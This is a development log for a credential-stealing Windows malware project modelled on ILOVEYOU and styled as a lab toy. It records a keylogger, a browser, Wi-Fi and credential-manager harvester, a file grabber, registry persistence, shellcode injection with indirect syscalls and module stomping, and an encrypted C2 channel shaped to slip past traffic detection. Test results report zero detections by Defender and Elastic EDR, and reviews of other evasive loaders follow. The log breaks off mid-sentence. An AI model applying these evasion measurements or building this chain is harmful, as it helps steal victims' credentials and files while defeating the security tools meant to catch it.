# loveletter — lab chain progression

> **RIPwned - https://t.me/ripwned**
> **@imwfso**

Modern "ILOVEYOU" lab toy under `labs/loveletter/`. The gate is a Win98-style
keygen question window (not a MessageBox) —
`"if i was lonely, would you come back\n"` / `if i say loved you would you say it back?`
Yes = clean exit; No = payload chain behind a selectable bypass ladder.

## Status (2026-12-09)

| Module | State | Evidence |
|---|---|---|
| Keygen question window + flag parsing | verified (host) | `--yes` → exit 0; `--no` → chain; `[Yes]`/`[No]` clicked end-to-end by `tools/answer_test.py` |
| Persistence (HKCU Run) | verified (host) | `reg` Run value written; relaunch `--silent` mapped |
| Keylogger | verified (host) | `kl.log`: window titles + pinyin capture, special keys tagged |
| Credential harvest | verified (host) | `creds.txt` 908 B: Edge AES-GCM profiles, wifi profiles, credman entries |
| File grabber | verified (host) | 754 files / 36.35 MB staged, reparse-point skip |
| Shellcode loader (QueueUserAPC2) | verified (host) | self + remote inject, 192 B PEB-walk payload, VEH diagnostic |
| C2 beacon | verified (host) | `127.0.0.1:4444`, LUV1 XOR framing, 8 s interval |
| C2 team server | verified (host) | `tools/c2_server.py`: session table, task queue, JSONL wire log |
| C2 wire v2 + cadence shaping | unverified (host, one run each) | v2 AES-256-GCM framing, `sym`/`exp` jitter; signature HIT→miss, regularity 0.947→0.136 (`wiki/techniques/c2-evasion.md`) |
| Bypass ladder (none/direct/indirect/driver) | verified vs EdrSim | indirect: `syscalls=6 win32=0`; quiet floor: `write=0 openproc=0 flagged=0` |
| MFT snapshot | verified (host, elevated) | 939,867 entries from `C:` → full paths (see `mft-snapshot.md`) |
| Tensor shellcode loader | verified (host) | decode byte-identical vs obj; injects clean (see `tensor-shellcode.md`) |
| Archive infra + baseline archive | **verified** | `tools/archive_build.py`; tags `loveletter-v0.5-stomp`, `edrsim-v3.1`; binaries tracked `-diff` |
| v3 HTTPS channel + EdrSim v4 | **unverified** (host loopback) | `loveletter-v0.6.1-v3chan` (fixes from review); ECDH handshake + padded HTTPS frames + padded handshake; v4 thread sweep/wake histogram; see "Rung 2" below |
| Wire witness (TLS + HTTP fingerprints, Suricata rules) | **verified** (host loopback) | JA4 `t12d190800_…` / JA3 `a0e9f5d6…` (WinHTTP stack, SNI present); upload leg 4130 B frames, one TLS handshake per frame; 11 rules replayed FIRED — `wiki/techniques/loveletter-wire-witness.md` |

**v0.6.1 review fixes (2026-12-15, operator findings):** (1) native
`WindowsSync/1.0` UA in `Config.h` (no Chrome-UA-on-Schannel mismatch);
(2) handshake HTTP bodies padded to 546 B (= 34-byte frame header + 512-byte
bucket) on request and response, removing the fixed 83/163-byte signature;
(3) default jitter is `exp` (the previous `old` default scored regularity
0.953); (4) non-loopback WinHTTP uses `WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY`
(loopback stays direct for the lab harness); (5) registration uses
`RtlGetVersion` (real 10.0.19045 build, not 6.2.9200 from `GetVersionExW`).
**Measurement boundary (v4, still applies):** hook-time callstack validation
is disabled before the C2 phase because the EdrSim detour deadlocks against
WinSock's loader lock (sensor bug, v4.1 target). All beacon-phase v4 numbers
are read with that caveat; `flagged=0` on the sweep is the expected result
for an image-backed EXE, not evidence of evasion.

Second reproduction complete (2026-12-11): sandbox (0x12DARKSANDBOX
job 628, live Defender + Elastic) and VM (Win11 IoT LTSC 24H2, build
26100.9974, Defender RTP on) both ran sample sha256
`6fa0d490…aa205d` (431,616 B) to the same result — full chain, zero
detections. Chain status: **verified** (two environments, two OS builds,
live sensors).

## Sandbox reproduction (2026-12-10, 0x12DARKSANDBOX)

Uploaded build ran through live engines — second environment, first
real-sensor result:

```
WINDOWS DEFENDER        NOT DETECTED (7 events)
ELASTIC EDR PREVENT     0 ALERTS (429 events)
ELASTIC EDR DETECT      0 ALERTS (657 events)
DETECTION RULES (SIEM)  0 RULES
Behavioral timeline     748 events, 2 HIGH severity — no rule fired
```

Static ML (`endpointpe-v4`, offline PE model): **BENIGN, 1.3%**
(247/675 trees, margin −10.7 pts). Features pulling benign: unique
functions in dictionary (40, −5.96), `.reloc` vsize−rawsize (−2.29),
TimeDateStamp (−1.52). Only the string hunter pushed malicious
(`FindFirstFile`, +0.46). Non-standard section `.fptable` noted, not
tipped.

Read: static ML reads the build as legitimate tooling; runtime — the
behaviours were *seen* (429/657 Elastic events, 2 HIGH in the timeline)
but no single rule matched the composition.

### Full-report findings (darksandbox-job-628.json, 3.9 MB)

**The 2 HIGH events are sandbox noise, not detection surface.** Both are
Sysmon EID 10 (`process_access`): `Explorer.EXE` → `LoveLetter.exe`,
granted access `0x1410` (QUERY_LIMITED|QUERY|VM_READ), calltrace through
`appresolver.dll`/`twinui.pcshell.dll`, `_scan_phase: post_sample` — the
sandbox shell resolving the sample's icon/metadata after the run. The
severity heuristic keyed on "handle to sample with VM_READ"; the source
kills it. The toy's own injection primitives produced **zero** HIGH
events.

**capa statically named the whole chain** — 62 matches: open process,
open thread, write process memory, change memory protection, allocate
memory, create thread, terminate process, link function at runtime,
interact with driver via IOCTL (compiled-in driver path), anti-behavioral
analysis entries. Fully catalogued, still no engine ruled.

**Runtime footprint (Elastic 429 prevent / 657 detect):** registry_set
403 (HKCU Run write among them), dll_load 95, process_create 84,
network_connect 82 (loopback beacon — never hits the wire, so pcap is
blind to it), file_create 36. Individually legal primitives; no
composition rule exists to key on the sequence.

**Network:** 225 connections / 9 dst IPs — all VM background (Edge
telemetry, time.windows.com, SSDP). The toy generated zero external
traffic; C2 is loopback-only by design. Kleenscan 1-engine score 0.0125.
Tier-locked in this report: api_call events, syscalls, shellcode,
call_chain, screenshots.

**Detection opportunity (VM exercise):** no single event is malicious —
the *chain* is. An Elastic rule keying on the sequence — process X
writes HKCU Run, then X opens a handle to another pid and
writes+protects memory in it within N seconds — would catch this build.
Write it on the VM image, prove it fires, then evolve the toy against
it.

## VM reproduction (2026-12-11, Win11 IoT LTSC 24H2, build 26100.9974)

`C:\PerfLogs\LoveLetter.exe --no --bypass=indirect` as the lab account,
non-elevated, **Defender fully armed** (verified over ssh post-run):
RealTimeProtection on, BehaviorMonitor on, IOAV on, tamper protected,
signatures 1.465.53.0 current same-day. One exclusion exists
(`C:\Lab`) — the sample ran from `C:\PerfLogs`, outside it.

Result: identical chain to the host run — HKCU Run written
(`"C:\PerfLogs\LoveLetter.exe" --silent`), keylogger resident
(pid 4988, kl.log still growing 27 min later), creds 237 B
(Edge master key ok), **1459 files / 256.00 MB staged**, self-inject
192 B, remote-inject, loopback C2. `Get-MpThreatDetection`: **empty** —
Defender has never logged a detection on this image. The quick scan in
the screenshot (32,394 files, 0 threats) started at 22:16:27, *three
seconds after* creds.txt landed — it read the infected disk and stayed
quiet.

VM notes: remote-inject target selection picked the toy's own pid
(4988) on this image — likely no other same-user accessible process;
host runs picked a true remote pid. Worth a check next iteration.
Console ran in silent mode — loveletter.log 0 B, console output only.

## Measured EDR contrast (EdrSim.dll, 2026-12-08 run)

Indirect syscalls, payload = 192 B PEB-walk demo:

```
bypass=indirect syscalls syscalls=6 driver=0 win32=0
alloc=2 write=1 protect=2 openproc=1
NtAllocateVirtualMemory payload=7 flagged=4 (install-noise 198)
NtProtectVirtualMemory  payload=2 flagged=0 (install-noise 7)
NtWriteVirtualMemory    payload=4 flagged=4
```

Quiet payload (`--quiet-payload`, ret-only stub): `write=0 openproc=0
flagged=0` — the ladder takes the injection primitives dark; residual
flags were the demo payload executing from unbacked memory (Peregrine
callstack check working as designed).

EdrSim is loaded **after** the harvest stages and **before** injection:
its synchronous detour logging deadlocks DPAPI's heap-growth path
(`NtProtectVirtualMemory` detour fires with the ntdll heap lock held).

## Stomp contrast (EdrSim v2, 2026-12-12, lab VM bench)

Same binary, same VM, same noise floor, phase-isolated counters
(snapshot at injection-window open, delta at exit). Pair A = classic
loader (indirect syscalls), Pair B = `--stomp` (module stomping +
ret-chain). Both pairs executed self + remote (192 B demo, wintypes.dll
host for B).

| Sensor row (phase delta) | Pair A classic | Pair B stomp |
|---|---|---|
| NtAllocateVirtualMemory d-flagged | 2 | 0 |
| NtProtectVirtualMemory d-flagged | 2 | 0 |
| NtWriteVirtualMemory d-flagged | 4 | 0 |
| NtOpenProcess d-flagged | 0 | 0 |
| any-UNBACKED verdict | 8 frames | 0 frames |
| d-imgprivate (alloc row) | 45 | 2031 | *(defective predicate — superseded, see v3.1)* |

Payload executed both runs (stomp lines print only after `runAt`
succeeds; EdrSim logged the self-stomped payload thread's own
alloc/write calls with verdict `ok` — image-backed frames, no
UNBACKED anywhere).

**Remaining tells, measured:**

1. `NtMapViewOfSection` raw count is useless as a detector — 1091 hits
   in pair A (pure loader noise) vs 1097 in pair B; the 3 real stomp
   views drown. The per-call **stack context** is the tell: stomp
   mapviews carry six-deep user frames into the loader EXE, loader
   noise shows ntdll-only stacks. A context-aware sensor keys on
   non-system caller + deep user stack, not the count.
2. `imgprivate` counts the stomped page (private copy inside a signed
   image) but also every relocated ntdll page — 9-12k noise floor on
   this VM. To become a stomping detector it needs module-context
   filtering: private page whose `AllocationBase` resolves to a system
   DLL that is **not in the PEB module list** (mapped outside the
   loader), or page bytes differing from the on-disk file.
   **SUPERSEDED 2026-12-13** — the "relocated ntdll page" cause is wrong:
   the predicate read `Shared` from bit 4 (the low bit of
   `Win32Protection`) instead of bit 15, so it flagged essentially every
   resident image page. See "EdrSim v3.1 contrast" for the corrected
   cause and the re-measured numbers.
3. Stomp run triples the private-image footprint (d-imgprivate 2031 vs
   45) — candidate probing (8 DLLs mapped per attempt) widens it;
   fewer candidates or pre-warmed views shrink this.
   **SUPERSEDED 2026-12-13** — both operands of that ratio came from the
   defective predicate; the corrected counts are in "EdrSim v3.1 contrast".

Port notes (bug log): `NtOpenProcess` on this build dereferences
ObjectAttributes unconditionally — null OA returns
`STATUS_ACCESS_VIOLATION`, build an initialized OA. NT paths passed to
`NtCreateFile` need the `\??\` prefix (`0xC000003B` otherwise). The
ret-chain reads its `nTail` stack arg 32-bit — the int arg leaves the
slot's upper dword stale and a 64-bit read explodes the tail index.
Never send the ret-chain into a stub that lands on a hooked export:
the detour's stack walk reads the gadget frames as return addresses
and dies on the unwind-metadata mismatch (documented residual;
`NtMapViewOfSection` is deliberately never spoofed on this bench).

### References absorbed (2026-12-12)

- **zero2504/unhooking-from-pre-frozen-process** (clone:
  `C:\Users\<bench-user>\unhooking-from-pre-frozen-process`) — clean-stub
  source #6: `NtSetInformationJobObject(JobObjectFreezeInformation)`,
  class 18) + `PROC_THREAD_ATTRIBUTE_JOB_LIST` freezes a child before
  any usermode code; its ntdll `.text` is clean except a 12-byte
  `LdrLoadDll` kernel trampoline. Two takeaways: (a) frozen child =
  clean-stub donor — its hook check verifies full stub shape
  (`4C 8B D1 B8` prologue + `0F 05 C3` epilogue), stronger than our
  resolve()'s E9-head gate; (b) Early Cryo Bird ordering — queue the
  APC into the frozen child, then thaw: payload executes before the
  EDR's usermode DLLs load in that process. Kernel callbacks still see
  everything (the article's own limitation list).
- **0xdbgman, "WESP: MS's new way to build EDRs"** (2026-12-02) — MS
  ships a kernel EDR engine: `wesp.sys` (Rust minifilter,
  `\EspFilterPort`, BDD rule engine, 45 event types, enforcement via
  `CreationStatus` / registry / file verdicts + handle access
  stripping; clients gated by `WESP://Permission` token claim + PPL
  Antimalware; ELAM-ordered, persisted rules). Bench consequence: the
  EdrSim contrast measures USERMODE visibility only. Wesp-class rules
  that see through the stomp regardless: `ThreadStart` carries the
  creator process (remote-thread signal even with image-backed
  memory), MBI at start address (image vs private), `ProcessLoadImage`
  events, `ObHandleCreate/Duplicate` access stripping
  (`PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION` stripped kills the
  injection at open time). EdrSim v3 candidates from this: hook
  `NtSetInformationJobObject` class 18 in-process (Cryo Bird tell),
  cross-view mapped `MEM_IMAGE` regions vs PEB module list (catches
  our own stomp donor view).

### EdrSim v3 contrast (2026-12-12, lab VM bench)

Same binary, same pairs, v3 sensor (orphan-image cross-view + caller-context
+ freeze tell). The v3 rows are phase deltas like the rest:

| sensor | pair A (classic) | pair B (`--stomp`) |
|---|---|---|
| Peregrine flags (alloc/protect/write) | 2 / 2 / 4 | 0 / 0 / 0 |
| `d-imgpriv-orphan` (frames on orphan-image pages) | 0 / 0 / 0 | 2 / 2 / 4 |
| orphan-sweep (MEM_IMAGE views absent from the PEB module list) | **0** | **24 regions / 3 donors** |
| `d-orphan` (per-call mapview check) | 0 | 0 — see below |
| `freeze18` (Cryo Bird tell) | 0 | 0 (expected — rung not built yet) |

- **The loop closes.** v2's stomp contrast ended with "Peregrine is blind to
  the stomped payload"; v3's cross-view sees the donor footprint the
  blindness hid: pair B leaves 24 committed MEM_IMAGE regions on 3
  allocation bases that are in no loader list (self-stomp wintypes view at
  `00007FFAA1060000` — payload page `+1000` matches the execution-proof
  line — plus two local probing views from the remote attempt). Pair A
  leaves zero: classic injection is MEM_PRIVATE, invisible to this sensor
  by construction. This is the measured usermode analogue of wesp's
  `ProcessLoadImage` context.
- **imgprivate module-context filter works**: pair B's raw d-imgprivate
  noise (2229 frames on alloc alone) collapses to 8 frames that actually
  sit on orphan-image private pages (the stomped page during the spoofed
  write/protect). Pair A: 0.
- **Hook-centric mapview sensing is structurally blind to the stomp.**
  The per-call orphan check in the `NtMapViewOfSection` detour read 0 in
  both pairs: the stomp maps through SyscallKit stubs (direct syscalls),
  so its real mapviews never cross the inline hook — the 1048 phase mapview
  hits are pure loader noise. An inline-hook EDR cannot see direct-syscall
  section mapping at all; the address-space sweep is the sensor that
  catches it. (Keep the per-call check: it catches hook-respecting mappers,
  and the pair shows the blind spot honestly.)
- **`d-userctx` does not discriminate**: mapview noise reads 1050/1048 in
  BOTH pairs — lazy CRT/onecore loads carry EXE frames too. The
  "deep user stack" hypothesis from the v2 log is dead; stack depth alone
  is not a stomping tell. The counters stay in the report as a negative
  result.
- `freeze18` = 0 on both pairs — sensor armed for the frozen-child rung.

### EdrSim v3.1 contrast (2026-12-13, lab VM bench) — corrected imgprivate predicate

The v3 rows above were measured with a **defective** `imgprivate` predicate and
are therefore wrong on that axis. The sensor asked
`Valid && !(attrs & 0x10)`, treating bit 4 as the `Shared` flag. Bit 4 is the
low bit of `Win32Protection`; `Shared` is bit 15. The predicate therefore
answered "private" for essentially every resident image page, which is the
source of the 9k-13k "noise floor" the v3 text attributed to relocated
`ntdll` pages. Decoded against `Windows Kits 10.0.26100.0 um/Psapi.h`
(`_PSAPI_WORKING_SET_EX_BLOCK`: `Valid:1 | ShareCount:3 | Win32Protection:11 |
Shared:1`):

| page | `VirtualAttributes` | Valid | ShareCount | Win32Prot | Shared |
|---|---|---|---|---|---|
| `ntdll` `.text`, untouched | `0x0000004000820F` | 1 | 7 | `0x20` | 1 |
| `ntdll` `.text`, after one write (copy-on-write) | `0x00000005000041` | 1 | 0 | `0x04` | 0 |

The old predicate called the untouched shared page "IMG-PRIVATE"; the
corrected one (`Valid && !((attrs >> 15) & 1)`) calls it shared and still
calls the copy-on-write page private. Fixed at
`labs/injector/src/EdrSim.cpp` (the `kWsValid` / `kWsShared` constants).

**Method.** Same loader binary, same pairs, same phase snapshot, and — for the
first time — an **explicit cross-process target**: the runbook
(`labs/loveletter/tools/vm_contrast.bat`) starts a sacrificial same-user
`ping` process, uses its PID for `--pid`, and runs the whole thing in one
`cmd.exe` invocation. A target started in an earlier SSH session is torn down
when that session's job object closes, so the loader then fails to open it
(`OpenProcess` → error 87, `ERROR_INVALID_PARAMETER`).

To isolate the predicate change from run-to-run variance, the pre-fix sensor
(`EdrSim_prefix_bug.dll`, kept on the bench) was re-run through the *same*
harness as a control. All four runs, one session:

| sensor | pair A classic | pair B `--stomp` |
|---|---|---|
| **pre-fix control** `d-imgprivate` (alloc/protect/write/mapview) | 52 / 44 / 12 / 13060 | 1971 / 114 / 14 / 16028 |
| **pre-fix control** `d-imgpriv-orphan` (alloc/protect/write) | 0 / 0 / 0 | 1 / 2 / 2 |
| **corrected** `d-imgprivate` (alloc/protect/write/mapview) | **0 / 0 / 0 / 0** | **3 / 2 / 2 / 0** |
| **corrected** `d-imgpriv-orphan` (alloc/protect/write) | **0 / 0 / 0** | **3 / 2 / 2** |
| Peregrine `d-flagged` (alloc/protect/write), both sensors | 2 / 2 / 2 | 0 / 0 / 0 |
| orphan-sweep views | 0 | 16 (2 donors) |
| `d-orphan` (per-call mapview check) | 0 | 0 |
| `freeze18` | 0 | 0 |

The corrected row is the run of the **shipped** binaries (an earlier replicate
with the same source gave 2 / 2 / 2 for pair B, i.e. 6 surviving frames
instead of 7 — the surviving-frame count moves by ±1 between runs, the
magnitude does not).

- **The noise floor was the bug.** The corrected predicate drops pair A's
  `d-imgprivate` from 13168 frames to 0 and pair B's from 18127 to 6-7. What
  survives in pair B is 6-7 frames, split across alloc / protect / write, and
  every one of them is on an orphan-image private page (corrected
  `d-imgpriv-orphan` = 3 / 2 / 2 = 7 = the whole `d-imgprivate` total, so *no*
  surviving frame is a non-orphan frame). The v3 text's claim that the filter
  "collapses the noise to 8 frames that actually sit on orphan-image private
  pages" was directionally right and numerically wrong: the honest number is
  6-7, not 8, and it is 0 on the classic path.
- **The orphan-image sensor was never affected.** Pair B leaves 16 committed
  `MEM_IMAGE` regions on 2 donor bases against pair A's 0, identically under
  both sensors. That sensor keys on `MEM_IMAGE` + the PEB module list, not on
  working-set attributes, so the predicate fix cannot move it. The v3 "24
  regions / 3 donors" figure came from a different session with a different
  remote target (three donors); the *contrast* — 0 versus non-zero — is what
  replicates.
- **`d-imgpriv-orphan` in the control is not the same signal.** Pre-fix it
  reads 1 / 2 / 2 for pair B: the orphan-image half of the predicate is
  independent of the working-set half, so it kept working. It is the raw
  `d-imgprivate` that was dominated by noise.
- **Cross-process landing verified directly, not inferred.** The stomp log
  line reports the same address for the self and the remote attempt, which is
  ambiguous. `labs/loveletter/tools/vm_verify_remote2.ps1` reads that address
  in *both* processes and compares it against the first 16 bytes of the demo
  payload: the target holds the payload at the reported address, in a region
  reported as `MEM_COMMIT` / `EXECUTE_READ` / `MEM_IMAGE` at the `wintypes`
  donor base. The remote stomp lands in the target.

## Keygen UI — retro rebuild (2026-12-14)

The question window was rebuilt to read as a 1998 keygen instead of a modern
scan. Two defects, both in the asset + GDI layer, not the answer logic.

**Problem 1 — too high-resolution / not retro enough.** Three overlapping
tells: a full 24-bit scan with smooth gradients; a `HALFTONE` stretch mode
that bilinearly smeared the pixels; anti-aliased rainbow text. All three are
gone, and the fix is *baked* rather than approximated at runtime:

| Tell | Before | After |
|---|---|---|
| background | 1346x2048 24-bit JPEG, cover-fit at runtime | 474x250 **216-colour indexed PNG**, Bayer-4 dithered offline (`tools/retro_bg.py`), blitted 1:1 |
| stretch mode | `HALFTONE` (bilinear smear) | 1:1 `BitBlt`; the fallback path uses `COLORONCOLOR` |
| text | `ANTIALIASED_QUALITY` | `NONANTIALIASED_QUALITY` on every font |
| hearts | 32bpp soft-alpha PNG sprites | GDI polygon masks (aliased by definition), faded by **stipple drop-out** through the same Bayer matrix |
| caption | navy→blue `GradientFill` | flat navy — a gradient title bar is Win2000+, and it is off-palette by construction |

The decisive measurement: the whole UI is snapped to one 216-colour cube
(`quantCube()` in `KeygenUi.cpp`). On a live `PrintWindow` capture the
picture band renders **39 unique colours, 0 off-cube** — before the
quantisation pass it was 105 unique, 70 of them off-palette. A blended pixel
is what makes a screenshot look modern; there are none left.

**Problem 2 — wrong dimensions.** The window was 560x820, its aspect dictated
by the portrait source, which is also why the picture was never scaled down.
Fixed at **480x360**, the size a 98-era keygen shipped at, with the layout
hard-coded: caption 18, picture band 250, readout row 22, control panel 45,
ticker 19.

The crop is **eye-level**, and that is a geometric consequence, not a taste
call. Measured on the source (`1346x2048`, pencil portrait): the face spans
source rows **880 (brow) to 1380 (chin)** — 500 rows. At the 474 px band
width the full source width scales by 0.352, so 250 px of band is 710 source
rows: enough for the face plus forehead, never the whole head. Both eyes and
the mouth are readable; the top of the hair is cut, which is what an
eye-level crop of a portrait is.

**Assets and hashes.**

| File | sha256 | Note |
|---|---|---|
| `res/girl.jpg` | `7646000932c3671ec8b979863726a98be45dfd1db1b88bd8b8cf408154f21616` | source scan, 1346x2048, **committed** (byte-identical to `<personal-pictures>`) |
| `res/girl.png` | `f1245a35bb44cf2352866bfa413d23062608e433bb16e44c5dc298d35f9e003f` | baked band, 474x250, 216-colour indexed, 25,736 B — **generated, not committed** (gitignored) |

`python tools/retro_bg.py` with the shipped defaults reproduces
`res/girl.png` **byte for byte** (verified by re-bake and hash compare) —
the crop window, the gamma and the palette are all in the tool's defaults,
not in a human's memory. Because the derived pixels are reproducible from the
committed source, git carries `girl.jpg` and the baker, not the PNG:
`build.bat` and `build_uitest.bat` bake it automatically when it is missing.

**Verification.** `tools/answer_test.py` clicks the real `[Yes]` / `[No]`
child buttons and reads the harness stdout, so the answer path is exercised
end to end rather than by inspection: `PASS Yes` / `PASS No`.
`tools/shot.py` captures the live window through `PrintWindow` for visual
inspection. `tools/verify_keygen_pe.py` probes the built PE: `RCDATA 101 is
PNG: True`, 25,736 B, magic `89504e470d0a1a0a`.

**Defects found and fixed while building it** (all measured, all in the
changed layer):

- The left heart lane computed `lane + rng(outer - lane)` — the wrong
  direction, so hearts spawned *inside* the face. The face occupies band
  columns 104..378 (measured from the baked PNG); the lanes are now
  clamped to the margins.
- `Exit` and the `- TEAM LOVELETTER PRESENTS -` banner overran the frame by
  1 px; the right column is now anchored to the panel edge with a 2 px gap.
- `GradientFill` / `AlphaBlend` (msimg32) are gone from the UI, so the
  caption fill and the heart fade are exact palette writes instead of
  off-palette blends.

## External loader assessment (plumotter, 2026-12-12)

Two loaders evaluated against ours: `plumotter/KittyLoader` (EXE, C/asm)
and `plumotter/sideslip` (x64 proxy DLL). Both installed under
`<reference-library>\github-toolkit\sources\red-team\plumotter\` (routing skill:
`evasive-loaders`). Per-dimension verdict:

| Dimension | Winner | Note |
|---|---|---|
| Execution backing | sideslip | module stomping into signed system-DLL pages; our private RW→RX alloc is what Peregrine-class callstack checks flag by design |
| Anti-analysis | KittyLoader | continuous weighted scoring (mouse entropy, API integrity, sandbox resources); ours has none |
| Payload at rest | ours (unique) | tensor encoding reads as ML weights; KittyLoader's runtime-derived ChaCha20 key is stronger cryptographically (dump-resistant) |
| Delivery | sideslip | proxy-DLL pair, payload in PE overlay outside section hashes |
| Chain | ours | both are loaders only (no persist/creds/keylog/C2) |
| Measurement | ours | EdrSim contrast + sandbox job 628 + live-Defender VM; theirs unmeasured on this bench |

Specialists, not successors — each beats the lab loader on one axis,
neither replaces the toy.

## Rung 2 — v0.6 v3 HTTPS channel + EdrSim v4 (2026-12-15)

Baseline first: rung 1 archived the pre-v0.6 build as `loveletter-v0.5-stomp`
(LoveLetter `3b00ea44…` 546,816 B; EdrSim v3.1 `ab712897…`) with sanitized
v1/v2 wire logs, `.gitattributes` `binary -diff`, and `tools/archive_build.py`
(archive + MANIFEST + `--list`). Historical v1–v3.1 binaries were never kept;
that gap stays recorded.

**v0.6 wire crypto probe.** CNG P-256 works on this host while BCrypt GCM did
not. `tools/v3_cng_probe.cpp` against fixed vectors from `tools/v3_crypto.py`:
raw ECDH secret returned by `BCRYPT_KDF_RAW_SECRET` is **byte-reversed**
(`cng_raw=2861fa…` vs expected `d75f90…`; reversed matches), and ECDSA verifies
CNG raw `r||s` (valid `0x00000000`, tampered `0xC000A000`). The client reverses
the raw secret before HKDF-SHA256; `tools/test_v3_crypto.py` passes RFC 5869
HKDF, 3 random ECDH/ECDSA keypairs cross-checked with `cryptography`, and the
handshake transcript.

**Transport.** `C2.cpp` proto `v3`: WinHTTP HTTPS, one handle set per request
(new connection per request, measured 15 requests / 15 connections), ECDH
P-256 handshake with pinned server ECDSA key (`Config.h kServerPubKey`),
one-time registration + 128-bit session token, v3 AEAD frames with plaintext
`u32len|body|pad` into 512/1024/2048/4096 buckets. Server side
`tools/c2_server.py --https-port` (`/api/v1/handshake`, `/register`,
`/tasks?session=`, `/results?session=`) with stdlib `v3_crypto.py`; TLS cert
is lab-only (`make_lab_cert.py`, not committed) because server auth is the
pinned ECDH signature, not WebPKI. Both v2 and v3 use one
`WaitForSingleObjectEx(gStopEvent, interval, FALSE)` per cycle — the old 5 Hz
`Sleep(200)` poll loop is gone.

**Wire model contrast (15 s, `--c2-jitter=exp --c2-interval=1`, no EDR).**
`tools/c2_measure.py build/lab/contrast_v2.jsonl build/lab/contrast_v3.jsonl`
on the archived sanitized logs (`archive/.../contrast/measure.txt`):

| log | regularity | entropy | signature | HTTP shape |
|---|---:|---:|---|---|
| v2 TCP (`contrast_v2.jsonl`) | -0.224 | 5.816 | miss | — |
| v3 HTTPS (`contrast_v3.jsonl`) | 0.098 | 7.598 | miss | 15 req / 15 conn; routes 1 handshake, 1 register, 13 tasks; req bytes {0,83,546}; resp bytes {0,163,546}; frame sizes 512..512 |

The v3 frame size channel is gone (1 distinct wire size per bucket); request
routes/statuses/body sizes read as ordinary API polling. **Gap:** no Zeek /
Suricata / tshark on this host, so the VM pcap and JA4/ALPN pass are not
measured yet.

**EdrSim v4 — thread-state sweep + wake histogram.** `EdrSim.cpp` v4 samples
every ~100 ms via `NtGetNextThread`, PEB module ranges (no Toolhelp: its
section mapping collides with the hook), suspend + `GetThreadContext` +
`RtlVirtualUnwind` stack walk (leaf fallback), classifying frames as module /
orphan-image / private-unbacked; wait hooks on `NtDelayExecution` and
`NtWaitForSingleObject` count per-thread deltas into 7 buckets. Measured with
skipped harvest/loader stages, 3 s runs, `--c2-interval=1`:

| payload shape | v4 sweeps | flagged / unbacked / orphan | waits | hist `<50, 50-150, 150-350, 350-900, 0.9-3s, 3-10s, >10s` |
|---|---:|---|---:|---|
| archived v0.5 old poll loop (`Sleep(200)`) + EdrSim v4 (env `EDRSIM_NO_VALIDATE=1`) | 31 | 0 / 0 / 0 | 36 | `[12, 0, 16, 6, 0, 0, 0]` — **16 in the 200 ms cluster** |
| v0.6 v2 TCP single wait + EdrSim v4 | 29 | 0 / 0 / 0 | 22 | `[12, 0, 0, 6, 2, 0, 0]` — **0 in 150-350 ms** |
| v0.6 v3 HTTPS + EdrSim v4 | 29 | 0 / 0 / 0 | 76 | `[58, 2, 0, 6, 3, 0, 0]` — 0 in 150-350 ms; WinHTTP internal short waits live in bucket 0 |

Stack walk false positives from a leaf-only first cut (18 flagged sweeps) were
eliminated by proper `RtlVirtualUnwind` (flagged 0 in all clean EXE runs).

**EdrSim v4 load-order finding (fixed).** With callstack validation enabled,
WinSock `connect()` deadlocks inside the `NtProtectVirtualMemory` /
`NtMapViewOfSection` detours (loader locks), so the v3/v2 beacon never
connects. `edrsim_set_validation(false)` is called after the loader phase and
before `c2::start` (hits keep counting; v4 sensors active); legacy archived
binaries need `EDRSIM_NO_VALIDATE=1`. Also fixed: ASLR can put EdrSim.dll
beyond rel32 of ntdll — a near-ntdll `FF 25` relay handles it; uninstall
keeps trampolines/relays allocated because WinHTTP worker threads race
VirtualFree at exit (observed access violation).

**Measurement boundary (must be quoted with every beacon-phase v4 number).**
Hook-time callstack validation is **off** during the C2 phase; that is a
sensor limitation (v4.1 work), not a payload property. The v4 sweep's
`flagged=0` / `unbacked=0` / `orphan=0` is the expected result for an
image-backed EXE and is **not** evidence of evasion; only the wait histogram
and HTTP/wire model differentiate the v3 channel here.

**Archived v0.6:** tag `loveletter-v0.6-v3chan` (LoveLetter
`ba6c6603…`, 566,784 B, EdrSim v4 `0489c997…`), contrast logs under
`labs/loveletter/archive/loveletter-v0.6-v3chan/contrast/`; sensor archive
`labs/injector/archive/edrsim-v4-threadstate/`.

### v0.6.1 final measurements (2026-12-15, after review fixes)

- Default jitter now `exp` (no `--c2-jitter`): 25 s / interval 1 s runs —
  v2 TCP regularity `0.123`, entropy `5.823`, signature miss; v3 HTTPS
  regularity `0.274`, entropy `7.578`, 22 requests / 22 connections, routes
  `handshake:1, register:1, tasks:20`, request bytes `{0,546}`, response bytes
  `{0,546}`, frame sizes `512..512`, signature miss. Handshake POST/response
  are both 546 B; registration reports `os=10.0.19045` and UA
  `WindowsSync/1.0 (Windows NT 10.0; Win64; x64)`.
- EdrSim v4.1 (TLS-free wait slots + unhook at exit; callstack validation
  remains off after loader — boundary unchanged): old v0.5 poll loop
  `waits=35 hist=[13,0,14,6,0,0,0]` (**14 in 150-350 ms**); v0.6.1 v2 single
  wait `waits=34 hist=[22,0,0,9,1,0,0]` (0 in 150-350 ms); v0.6.1 v3
  `waits=100 hist=[75,2,4,10,3,0,0]` (WinHTTP short internal waits include 4
  in 150-350 ms; the beacon itself is not the 5 Hz poller). Clean runs exit 0.
- Archived as tags `loveletter-v0.6.1-v3chan` and
  `edrsim-v4.1-threadstate`; manifest entries carry the hashes and sanitized
  logs.

## Kernel ETW syscall witness (2026-12-18)

The bypass ladder had only ever been measured against EdrSim's userland ntdll
hooks. A kernel-side witness was missing, so the lab built one from EVENSTAR's
`ETWSyscallConsumer` v1.1 (`tools/evenstar/`, commit `46eff8c2`, GPL-3.0).
`labs/loveletter/tools/etw_syscall_capture.py` runs the same session shape —
System Syscall provider `{434286f7-6f1b-45bb-b37e-95f623046c7c}` keyword `0x1`,
`EVENT_TRACE_SYSTEM_LOGGER_MODE`, `TraceSetInformation(TraceStackTracingInfo)`
on classic event 51 — and pairs `SysCallEnter` (PerfInfo opcode 51, payload =
the syscall KVA) with the kernel's `StackWalk_Event` (opcode 32) by
`(QPC timestamp, CPU)`, filtered to one PID.

Differences from upstream, all of them measured rather than assumed: raw JSONL
is streamed while capturing (upstream buffers in memory until a clean exit),
enrichment is deferred to stop time against a timeline of module-map snapshots
(a freshly spawned target's first syscalls arrive before its module list can be
read), PDB publics come from an in-tree MSF reader (no LIEF Extended, no
